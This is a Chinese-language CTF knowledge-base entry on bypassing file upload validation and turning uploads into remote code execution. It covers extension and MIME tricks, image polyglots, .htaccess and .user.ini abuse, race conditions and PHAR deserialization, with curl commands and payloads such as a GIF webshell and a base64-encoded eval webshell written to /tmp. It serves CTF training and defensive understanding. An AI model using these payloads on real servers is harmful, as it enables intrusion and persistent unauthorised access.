---
title: CTF Web - 文件上传绕过与利用链
categories:
  - web
topics:
  - file upload
  - content-type bypass
  - extension blacklist
  - image polyglot
  - htaccess
  - phar
signals:
  - 上传点
  - 头像上传
  - 附件功能
  - 白名单/黑名单
  - 二次渲染
  - 图片马
load_when: 题目有上传点、头像/附件功能，或需要把上传文件变成 RCE/任意文件读取。
---

# CTF Web - 文件上传绕过与利用链

> **适用版本**: Apache 2.4 / Nginx 1.24–1.27 / PHP 7.4–8.4 / Tomcat 9–11 / IIS 10
> **最后更新**: 2026-12-14
> **覆盖**: 四层校验判定、扩展名与 MIME 映射、内容检测与二次渲染、文件名/路径技巧、.htaccess 与 .user.ini、条件竞争、PHAR 反序列化
> **参考**: OWASP File Upload Cheat Sheet、Apache/Nginx/PHP 官方文档、phar 反序列化研究
> **边界**: 本文讲「上传点本身怎么打」；上传后的深度利用（临时文件包含、session 竞争、日志投毒、filter chain 写 shell）见 `knowledge/web-file-inclusion-rce.md`，沙箱逃逸与免杀落地见 `knowledge/web-upload-sandbox-evasion.md`，Webshell 检测对抗见 `knowledge/web-webshell-av-bypass.md`，文件上传大专题的其余视角见 `knowledge/web-file-upload-deep.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 页面有 `<input type="file">`、拖拽区、头像裁剪、附件、导入 CSV/Excel。
- 上传后返回「相对路径/绝对路径/访问 URL」，或能在页面上直接访问到文件。
- 上传失败时返回具体原因（「只允许 jpg」「文件类型不符」），比「上传失败」信息量大得多。
- 后台有「素材库」「文件管理」，说明文件落在可访问目录。

### 5 分钟检查清单

```bash
# 1. 抓包看请求：multipart 字段名、filename、Content-Type
# 2. 试最基础：改 Content-Type、改扩展名、加 .txt/.jpg
# 3. 看返回：是否回显路径、是否校验内容
curl -s -F "file=@x.php;type=image/jpeg;filename=x.jpg" http://t/upload.php

# 4. 探测解析：上传 .php/.phtml/.jsp 是否可访问
curl -sI http://t/uploads/x.jpg

# 5. 探测目录：是否开 autoindex、是否有 .htaccess 生效
curl -s http://t/uploads/
```

判读：返回 URL 且 `Content-Type` 为 `text/html` 说明可执行；返回下载说明只存不解析；返回 403 说明目录被禁但文件可能在。

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 只允许 jpg/png 且能正常显示 | 白名单 + 内容校验，走图片马/二次渲染 |
| 提示「非法文件类型」但改 Content-Type 后通过 | 只校验 MIME 头 |
| 改后缀失败、改 MIME 成功 | 扩展名白名单在前、MIME 在后 |
| 上传后文件被重命名为随机串 | 需要结合解析漏洞或包含点 |
| 上传 zip 后能解压 | Zip Slip / 解压后二次上传 |
| 上传即生成缩略图 | 二次渲染，必须把 payload 塞进渲染后仍保留的块 |

## 核心知识点

### 1. 上传点的四层判定与决策树

任何上传功能都可以拆成四层：**前端校验**（`accept`、JS 后缀判断）、**传输层**（`Content-Type`、`Content-Disposition`）、**服务端校验**（扩展名、MIME、magic bytes、二次渲染）、**落地与执行**（存储路径、是否可访问、解析配置）。CTF 里绝大多数题只在一两层上做文章，所以第一步不是急着构造 payload，而是判定「哪一层在拦我」。

判定方法很土但有效：对同一个文件分别改「后缀」「`Content-Type`」「文件头」三个变量，看哪次通过。三次都失败说明有多层校验叠加；只有改后缀通过说明只查后缀；只有改 `Content-Type` 通过说明只查 MIME。

决策树可以写成下面这样，按「代价从低到高」排：

1. 后端完全不校验 → 直接传 `.php`。
2. 只校验 `Content-Type` → 保留原后缀，改 MIME 为 `image/png`。
3. 后缀黑名单 → 试 `.php3/.php5/.phtml/.pht/.phar`、大小写 `.PHP`、`.php.`、`.php::$DATA`（Windows）、`.php%00.jpg`（PHP < 5.3.4）。
4. 后缀白名单 → 两条路：一是找「白名单后缀本身可解析」的配置（`.phtml`、`.jspx`），二是用 `.htaccess`/`.user.ini`/`.config` 改解析规则，三是图片马 + 包含点。
5. 有内容检测（`getimagesize`、magic bytes）→ 图片马；有二次渲染 → 只保留渲染后仍存在的元数据块。
6. 上传目录不可访问/不解析 → 转向「上传到临时目录 + 条件竞争」或「上传 + 文件包含」。

为什么按这个顺序：1–3 只需改请求，几秒钟；4 需要知道服务器类型和解析配置；5–6 需要构造文件或抢时间窗。先做便宜的，能省掉大量试错。

还有一个常被忽略的判定点：**上传目录和网站根目录的关系**。`/uploads/x.php` 能访问不代表能执行，取决于该目录有没有 `php_admin_flag engine off`、`location ~ \.php$` 是否匹配到它、`open_basedir` 是否允许。反过来 `/uploads` 返回 403 也可能通过别名、软链接、`../` 访问到真实文件。

### 2. 扩展名、MIME 与服务端映射

黑名单永远漏：PHP 的 `.php3/.php4/.php5/.php7/.phtml/.pht/.phar/.inc`、ASP 的 `.asa/.cer/.cdx/.aspx`、JSP 的 `.jspx/.jspf/.jsw/.jsv`。判断某个后缀是否可解析，看的是服务器配置而不是后缀本身：

| 服务器 | 默认可解析后缀 | 关键配置 |
| --- | --- | --- |
| Apache + mod_php | `.php .php3 .php4 .php5 .phtml`（取决于 `AddType`） | `AddHandler`/`AddType`、`<FilesMatch>` |
| Nginx + PHP-FPM | `.php`（`location ~ \.php$`） | `fastcgi_split_path_info`、`try_files` |
| IIS + ASP.NET | `.aspx .ashx .asmx .asp` | 处理程序映射、`web.config` |
| Tomcat | `.jsp .jspx .jspf` | `conf/web.xml` 的 `jsp` servlet 映射 |
| Node/Express | 无默认解析 | 取决于 `express.static` 与模板引擎 |

MIME 校验的绕过面更窄：`Content-Type` 是客户端给的，改就完了。真正难的是服务端用 `finfo_file`/`mime_content_type` 读文件头——这两者看的是 magic bytes，改 MIME 无用，必须构造真实文件头。`getimagesize()` 更严：不仅看头，还要求能解析出宽高，所以「GIF89a + PHP」能过 `getimagesize`，但「PNG 头 + 非法 IHDR」会失败。

白名单场景还有一类「合法后缀 + 解析漏洞」：`.jpg` 在 Apache 的 `mod_php` 下本不解析，但如果配置了 `AddHandler php-script .jpg` 就解析；Tomcat 里 `/x.jsp;.jpg` 的路径参数在某些版本会被当作 `.jsp` 处理。判断依据只有一个：**能不能访问到一个已知后缀的文件并看到它被执行**，而不是猜。

IIS 还有一层「文件扩展名映射」的历史坑：`x.asp;.jpg`、`x.asp/` 在旧版本（IIS 6 时代）会被当作 `.asp`，现代 IIS 10 已修，但 `.asa`/`.cer` 仍可能映射到 ASP 处理程序。测法：传一个 `.asa` 内容为 `<% Response.Write("X") %>`，看是否返回 `X`。

### 3. 内容检测与二次渲染

内容检测分三档。第一档只看前几个字节（`GIF89a`、`\x89PNG`、`\xFF\xD8\xFF`），图片马直接过。第二档用 `getimagesize()`/`exif_imagetype()`，要求结构可解析，仍可用真实图片拼接 payload。第三档是二次渲染：上传后服务端用 GD/ImageMagick 重新编码，payload 可能被丢弃。

对付二次渲染要理解编码器保留什么：

| 格式 | 二次渲染后保留 | payload 放哪 |
| --- | --- | --- |
| GIF | 调色板、部分注释块 | 注释扩展（`0x21 0xFE`） |
| JPEG | 量化表、部分 EXIF | EXIF `UserComment`、APP1 段 |
| PNG | `tEXt`/`zTXt` 块（部分库会删） | `tEXt` 的 keyword/value |
| WebP | 元数据块 | `EXIF`/`XMP` chunk |

实操经验：GIF 的注释块在 GD 重绘后经常保留，是最稳的；JPEG 的 EXIF 在 ImageMagick 下会被剥，但在 GD 的 `imagejpeg` 下基本保留；PNG 的 `tEXt` 要看库版本，PHP 8 的 GD 默认保留。判断方法：上传后把文件下载回来，`xxd` 搜自己的标记串。

另一类检测是「文件大小/尺寸」：太大直接拒。这时把 payload 压到最小（`<?=` 短标签、无空格）并裁小图片尺寸。尺寸限制还会和「二次渲染」叠加——渲染后尺寸不变，但内容变了，所以必须先下载回来验证再决定放哪段。

还有一类是「文件类型白名单 + 解析器探测」：用 `new finfo(FILEINFO_MIME_TYPE)` 读出来的类型必须等于 `image/png`。这种校验无法靠改 `Content-Type` 过，但可以用「真实 PNG 结构 + 在 `tEXt` 里塞 PHP」过，因为文件类型判定只看结构，不看尾部追加的字节。

尺寸与格式的交叉限制也常被用来卡 payload：只允许 100×100 以下、只允许 PNG。此时先量出「最小合法文件」——1×1 的 GIF 只有 35 字节，1×1 PNG 约 67 字节，把 payload 塞进注释块后仍能过尺寸检查。若服务端还校验 `filesize` 上限，就把注释块放在文件最前面（GIF 的注释扩展紧跟在逻辑屏幕描述符之后），让截断只伤到尾部而保不住 payload 的情况可预期。

### 4. 文件名与路径技巧

文件名是最容易被忽视的攻击面。常见拼接方式：`$dir . "/" . $filename`、`move_uploaded_file($tmp, $dir . $name)`、`path.join(uploadDir, file.originalname)`。可利用的点：

- **路径穿越**：`filename="../../shell.php"`，若后端不 `basename()` 就直接落到上级目录。
- **绝对路径**：`filename="/var/www/html/x.php"`，PHP 的 `move_uploaded_file` 会按绝对路径落盘。
- **Windows ADS**：`x.php::$DATA` 让 `x.php` 的校验通过而数据流落到 `x.php`；`x.php.` 末尾点被 Windows 截断。
- **空格与点**：`x.php `、`x.php.` 在 Windows 下会被规范化成 `x.php`。
- **Unicode/大小写**：`.PhP`、`.php5`、`%2e` 双重编码；某些 WAF 只匹配小写。
- **空字节**：`x.php%00.jpg` 在 PHP < 5.3.4 的 `move_uploaded_file` 里被截断（现代版本已修，别再当通用技巧）。
- **超长文件名**：超过 255 字节被截断，可能把 `.jpg` 截掉留下 `.php`。

还要注意「上传后的重命名」：如果后端用 `md5(file)`、`uniqid()`、时间戳命名，路径穿越就没意义，得转向「重命名规则可预测 + 目录可列」或「上传 + 包含」。如果后端保留原文件名但放在随机目录，重点变成「拿到完整路径」——响应体、`Location`、错误信息、目录爆破都是入口。

文件名里的空格与引号还会影响「上传后触发的解析器」：ImageMagick 的 `convert` 对文件名做 shell 拼接时，`;` 和反引号可能命令注入（CVE-2016-3714 时代的 `ImageTragick`）；`ffmpeg` 的 concat 也不是完全安全。CTF 里如果上传后服务端自动调用 `convert`，可以直接测文件名注入。

### 5. 解析配置：.htaccess、.user.ini 与 web.config

当白名单挡住了脚本后缀，改「解析规则」往往比硬绕更省事。三个文件各有适用面：

- **`.htaccess`**（Apache）：`AddType application/x-httpd-php .jpg` 让 jpg 当 PHP 跑；`SetHandler application/x-httpd-php` 让目录下所有文件都跑；`php_value auto_prepend_file "shell.php"` 让每个请求先包含。前提是 `AllowOverride` 允许、且能上传到目标目录。
- **`.user.ini`**（PHP-FPM/CGI）：`auto_prepend_file=shell.jpg` 对**整个目录**生效，且不需要 Apache 支持，只要 PHP 以 FastCGI 跑。注意它只对 `PHP_INI_PERDIR` 级别的指令生效，且需要等待 `user_ini.cache_ttl`（默认 300 秒）刷新。
- **`web.config`**（IIS）：`<handlers>` 里加 `.jpg` 的映射，或 `<staticContent>` 改写。IIS 默认禁止上传 `.config`，需要先绕过后缀校验。

判断服务器类型：响应头 `Server: Apache/2.4.x`、`X-Powered-By: PHP/8.x`、错误页样式、`/index.php` 与 `/index.jsp` 是否存在。Nginx 不吃 `.htaccess`（即使文件存在也不解析），这是最常见的误判。

`.htaccess` 生效还有一个前提：上传目录必须是「被 Apache 当作配置目录」的目录——如果上传目录在 `DocumentRoot` 之外，或者 `AllowOverride None`，写了也白写。验证方法是上传后访问一个已知不存在的路径，看 404 页面是否变成 Apache 的默认样式（说明配置被读）。

`.user.ini` 的实验细节：它必须放在**脚本所在目录**（或其上级到 `doc_root` 的某层），且文件名严格是 `.user.ini`；上传时容易被后缀白名单拦，需要先找允许 `.ini` 或任意扩展名的点。写入后每个请求都会 prepend，等价于「免费包含」，比 `.htaccess` 更万能但也更容易被 `open_basedir` 限制。

三种配置文件都失败时，回到「解析漏洞」本身：找 `AddHandler` 漏配的后缀（如 `.php7` 在旧版 Apache），或利用 `try_files $uri $uri/ /index.php?$query_string` 把不存在的路径交给前端控制器，让 `index.php` 的 `route` 参数变成可控路径。
### 6. 条件竞争与临时文件

当「上传 → 校验 → 删除」在时间上分离时，就存在竞争窗口。典型代码：

```php
if (move_uploaded_file($_FILES['f']['tmp_name'], $path)) {
    if (!check($path)) { unlink($path); echo "bad"; }
}
```

请求在 `unlink` 之前访问 `$path` 就能拿到文件。利用方式：高并发上传 + 高并发访问，用多线程脚本以毫秒级间隔抢。PHP 的临时文件在 `upload_tmp_dir`（默认 `/tmp`），上传请求结束后才删除，所以「上传未完成时临时文件已存在」也可利用——尤其是 `php://input` 相关的包含点。

另一个变体是「上传后校验失败但文件已落地」：校验只在前端做，或后端 `unlink` 失败（权限、路径拼接错），文件留在盘上。排查方法：上传一个明显违规的文件，看响应后再访问试探路径。

竞争的成功率取决于窗口长度和请求速率。窗口是 `check()` 的耗时（大文件校验更慢），速率取决于并发数和网络。脚本里别用 `sleep`，用 `ThreadPoolExecutor` + 无间隔重试，命中后立刻 `GET` 保存内容——晚几毫秒文件就被删了。

还有一个更隐蔽的窗口：**数据库事务**。文件先落盘写库，事务回滚后文件不删（无外键/无清理任务），这时文件长期存在但页面不展示。访问路径只能靠猜或目录列表，成功率和「随机名」直接相关。

PHP 的临时文件还有一层可预测性：`$_FILES['f']['tmp_name']` 形如 `/tmp/phpXXXXXX`（6 位随机），但在高并发下同一进程会复用 ID 空间；`session.upload_progress` 开启时会生成 `sess_<PHPSESSID>`，名字完全可控——这条链在上传点只做「写临时文件」时特别有用，详见 `knowledge/web-file-inclusion-rce.md` 的临时文件竞争一节。

竞争脚本的工程细节：用 `threading.Barrier` 让上传与访问同时起跑，访问线程不要复用连接池（连接复用的排队会掩盖窗口）；命中后立刻把响应体写盘，并在下一轮前判断 `len(body) > 阈值` 就退出。失败重试上限设成 500–2000 次，超过就说明窗口对不上号，该换策略而不是加线程。

### 7. 上传原语：PHAR 与「上传即反序列化」

`phar://` 的元数据在文件被 `file_exists`/`fopen`/`getimagesize` 等「phar 感知」函数打开时会自动反序列化。所以只要能上传一个「看起来像图片」的 phar 文件，再找到一个能触发 phar 解析的点（通常是文件操作函数），就能在不写 shell 的情况下拿到反序列化。

构造要点：`phar.readonly=0`（CLI 下 `php -d phar.readonly=0 gen.php`）、stub 必须以 `__HALT_COMPILER();` 结尾、扩展名随意（`.jpg`/`.gif` 都行，因为 phar 靠内容识别）。上传后触发点要找 `file_exists($user_input)`、`getimagesize`、`md5_file`、`file_get_contents` 这类函数——很多框架的图片处理、缓存、模板编译都会碰。

现代 PHP 8 对 phar 的元数据反序列化有额外限制（`phar.readonly` 只影响写，不影响读；`unserialize` 的 `allowed_classes` 不影响 phar 元数据），所以这条链在 8.x 上仍然成立，只是需要目标存在可用的 gadget。gadget 的构造见 `knowledge/web-laravel.md`（PHP 框架链）与 `knowledge/web-java-gadget-chains.md`（Java 链，对照用）。

另一个原语是「上传 `.so` + `LD_PRELOAD`」：如果服务端会执行上传目录里的程序，或在重启时加载配置里的 `.so`，上传恶意动态库即可劫持。CTF 里更常见的是上传 `.php` 被拦后改传 `.so` 再配合 `auto_prepend_file` 的 `extension=` 指令。

phar 的检测点容易被忽视：`Phar::interceptFileFuncs()` 不开启时，只有显式 `phar://` 才会解析；但 `file_exists`/`is_file`/`stat` 在目标路径是本地文件时会走 phar 自己的 stream wrapper，从而触发元数据反序列化——这也是为什么「上传一个 .jpg 再让后台做 `is_file($uploaded)`」就能打。触发成功的证据是 PHP 的 `unserialize` 被调用（可用 `__wakeup` 里写文件验证），而不是「报错」。

## 攻击链与解题流程

### Step 1：定位上传点与校验类型

**前置条件**：已登录（或匿名）能访问上传功能；有抓包工具。

**命令**：

```bash
# 最小探测：三个变量分别改
curl -s -F "f=@a.php;type=image/png" http://t/upload
curl -s -F "f=@a.jpg;type=application/x-php" http://t/upload
curl -s -F "f=@a.png;type=image/png" http://t/upload
```

**预期输出**：至少一个返回成功/路径；对比成功与失败的响应差异，推断校验层。

**失败分支**：

- 全部失败且提示「文件类型不允许」→ 白名单 + 内容校验，转图片马。
- 全部失败且无提示 → 可能是前端拦截，先看 JS 与表单 `accept`。

### Step 2：选择绕过策略

**前置条件**：已知校验层；知道服务器类型（响应头/错误页）。

**命令**：

```bash
# 后缀黑名单试探
for e in php3 php5 phtml pht phar PHP Php; do
  curl -s -o /dev/null -w "$e %{http_code}\n" -F "f=@a.php;filename=a.$e" http://t/upload
done
```

**预期输出**：某些后缀返回 200 且路径可访问；再访问该路径看是否执行（`?cmd=id`）。

**失败分支**：

- 全部 200 但访问返回源码 → 目录不解析，转向包含点或 `.htaccess`。
- 全部 403/400 → 白名单严格，转 Step 3。

### Step 3：构造可执行落地件

**前置条件**：已知白名单后缀；已知是否二次渲染。

**命令**：

```bash
# GIF 图片马（不二次渲染场景）
printf 'GIF89a\x01\x00\x01\x00\x00\x00\x00;' > p.gif
printf '<?php echo shell_exec($_GET["c"]); ?>' >> p.gif
curl -s -F "f=@p.gif;type=image/gif" http://t/upload

# PHAR 图片马（触发点在文件操作）
php -d phar.readonly=0 gen.php > p.jpg
curl -s -F "f=@p.jpg;type=image/jpeg" http://t/upload
```

**预期输出**：上传成功并返回路径；访问路径若返回图片二进制说明只存不解析。

**失败分支**：

- 图片被重绘、payload 丢失 → 改用 `tEXt`/EXIF 携带，或改打 `.htaccess`。
- 上传后文件被删 → 条件竞争。

### Step 4：触发执行或包含

**前置条件**：拿到文件路径；存在可包含点或可执行目录。

**命令**：

```bash
curl -s 'http://t/uploads/p.gif?c=id'
curl -s 'http://t/index.php?page=phar://uploads/p.jpg/x'
curl -s 'http://t/index.php?page=/var/www/html/uploads/p.gif'
```

**预期输出**：`uid=...` 或命令回显，说明 RCE 成立。

**失败分支**：

- 包含后被追加 `.php` → 用 `%00`（旧版）或路径穿越 + 已存在文件。
- `phar://` 报错 → 检查 `phar.readonly` 与 stub 结尾。

### Step 5：升级为稳定利用

**前置条件**：已有命令执行/文件读取。

**命令**：

```bash
# 写一个更稳的 webshell，避免每次抢竞争
curl -s 'http://t/uploads/p.gif?c=echo%20PD9waHAgZXZhbCgkX1BPU1RbJ2MnXSk7Pz4%3D|base64%20-d%3E/tmp/s.php'
```

**预期输出**：`/tmp/s.php` 存在，后续用 `POST c=` 稳定执行。

**失败分支**：

- 目录不可写 → 换 `/tmp`、`/dev/shm`，或用 `php://filter` 链（见 `knowledge/web-file-inclusion-rce.md`）。
- `disable_functions` 挡了 `shell_exec` → 换 `system`/`popen`/`proc_open`，或走 `LD_PRELOAD`。

## 常见变体与绕过

- **双后缀**：`x.php.jpg`、`x.jpg.php`，取决于解析取哪一段。
- **分号/路径参数**：`x.php;.jpg`（Tomcat/IIS 的路径参数解析）。
- **`::$DATA`**：Windows 下 `x.php::$DATA` 落地为 `x.php`。
- **大小写**：`.PhP`、`.pHp5`。
- **空格/点截断**：`x.php `、`x.php.`。
- **超长名**：`A*250 + .php` 触发截断。
- **竞争**：上传后校验前访问。
- **`.user.ini`**：`auto_prepend_file` 全目录生效。
- **`.htaccess`**：`AddType`/`SetHandler`。
- **zip 上传**：解压穿越（Zip Slip）。
- **图片二次渲染**：EXIF/`tEXt` 携带。
- **上传 + 包含**：`phar://`、`zip://`、`data://`（需 `allow_url_include`）。

## 工具与脚本模板

- **Burp Suite**：改包、重放、Intruder 批量试后缀。
- **`curl -F`**：最小复现。
- **`exiftool`**：写 EXIF 注释。
- **`gifsicle`/`convert`**：构造/重绘图片。
- **`phpggc`**：生成 phar gadget。
- **`phar` 脚本**：自建元数据。
- **`ffuf`**：爆破上传目录与文件名。
- **`nuclei`**：上传点指纹。
- **`weevely`/`antsword`**：落地后的管理。
- **`requests`/`aiohttp`**：竞争脚本。
- **`binwalk`**：确认图片结构。
- **自写 Python**：见下，四层校验探测。

```python
#!/usr/bin/env python3
"""只读探测：对上传点分别改后缀/MIME/文件头，记录哪一层放行。"""
import sys
import requests

URL = sys.argv[1]
PAYLOAD = b"<?php echo 1; ?>"
CASES = [
    ("baseline.php", "application/x-php", PAYLOAD),
    ("mime.php", "image/png", PAYLOAD),
    ("gif.php", "image/gif", b"GIF89a" + PAYLOAD),
    ("gif.png", "image/png", b"GIF89a" + PAYLOAD),
]

for name, ctype, body in CASES:
    r = requests.post(
        URL,
        files={"file": (name, body, ctype)},
        timeout=10,
        allow_redirects=False,
    )
    print(f"{name:14} {ctype:18} {r.status_code} {r.text[:80]!r}")
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 以为改了 MIME 就过 | 仍报非法类型 | 服务端看 magic bytes，需图片头 |
| 上传成功≠可执行 | 访问返回源码 | 检查目录解析配置 |
| `.htaccess` 无效 | 访问仍是 404 | Nginx 不解析，或 `AllowOverride None` |
| `.user.ini` 立刻不生效 | 等 300 秒或重启 | `user_ini.cache_ttl` |
| 竞争脚本太慢 | 总是拿不到 | 并发 + 无间隔重试 |
| phar 报 `phar.readonly` | 生成失败 | CLI 加 `-d phar.readonly=0` |
| 二次渲染丢 payload | 下载回来搜不到 | 换块（tEXt/注释） |
| 路径穿越无效 | 文件仍在原目录 | 后端做了 `basename()` |
| 后缀大小写无效 | `.PHP` 被拒 | 可能还有内容校验 |
| 乱用 `%00` | 现代 PHP 无效 | 只在 < 5.3.4 有效 |

## 进阶方向

- 上传 + 反序列化组合（phar、`.so` 上传、`LD_PRELOAD`）。
- 图像处理库漏洞（ImageMagick、libvips、GD 的 CVE）。
- 云存储直传（S3 presigned URL、OSS 回调）与签名校验。
- 上传到 CDN 后的一致性（缓存键、边缘执行）。
- 用上传点做 SSRF（通过文件 URL 触发服务端抓取）。

## 参考来源

- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html) — 访问于 2026-12-14
- [PHP 文件上传文档](https://www.php.net/manual/en/features.file-upload.php) — 访问于 2026-12-14
- [PHP phar 文档](https://www.php.net/manual/en/phar.using.object.php) — 访问于 2026-12-14
- [Apache mod_php 配置](https://httpd.apache.org/docs/2.4/mod/mod_php.html) — 访问于 2026-12-14
- [Nginx PHP-FPM 配置](https://www.nginx.com/resources/wiki/start/topics/examples/phpfcgi/) — 访问于 2026-12-14
- [IIS 请求筛选](https://learn.microsoft.com/en-us/iis/manage/configuring-security/use-request-filtering) — 访问于 2026-12-14
- [Tomcat 安全配置](https://tomcat.apache.org/tomcat-10.1-doc/security-howto.html) — 访问于 2026-12-14
- [phar 反序列化分析](https://blog.ripstech.com/2018/php-object-injection/) — 访问于 2026-12-14
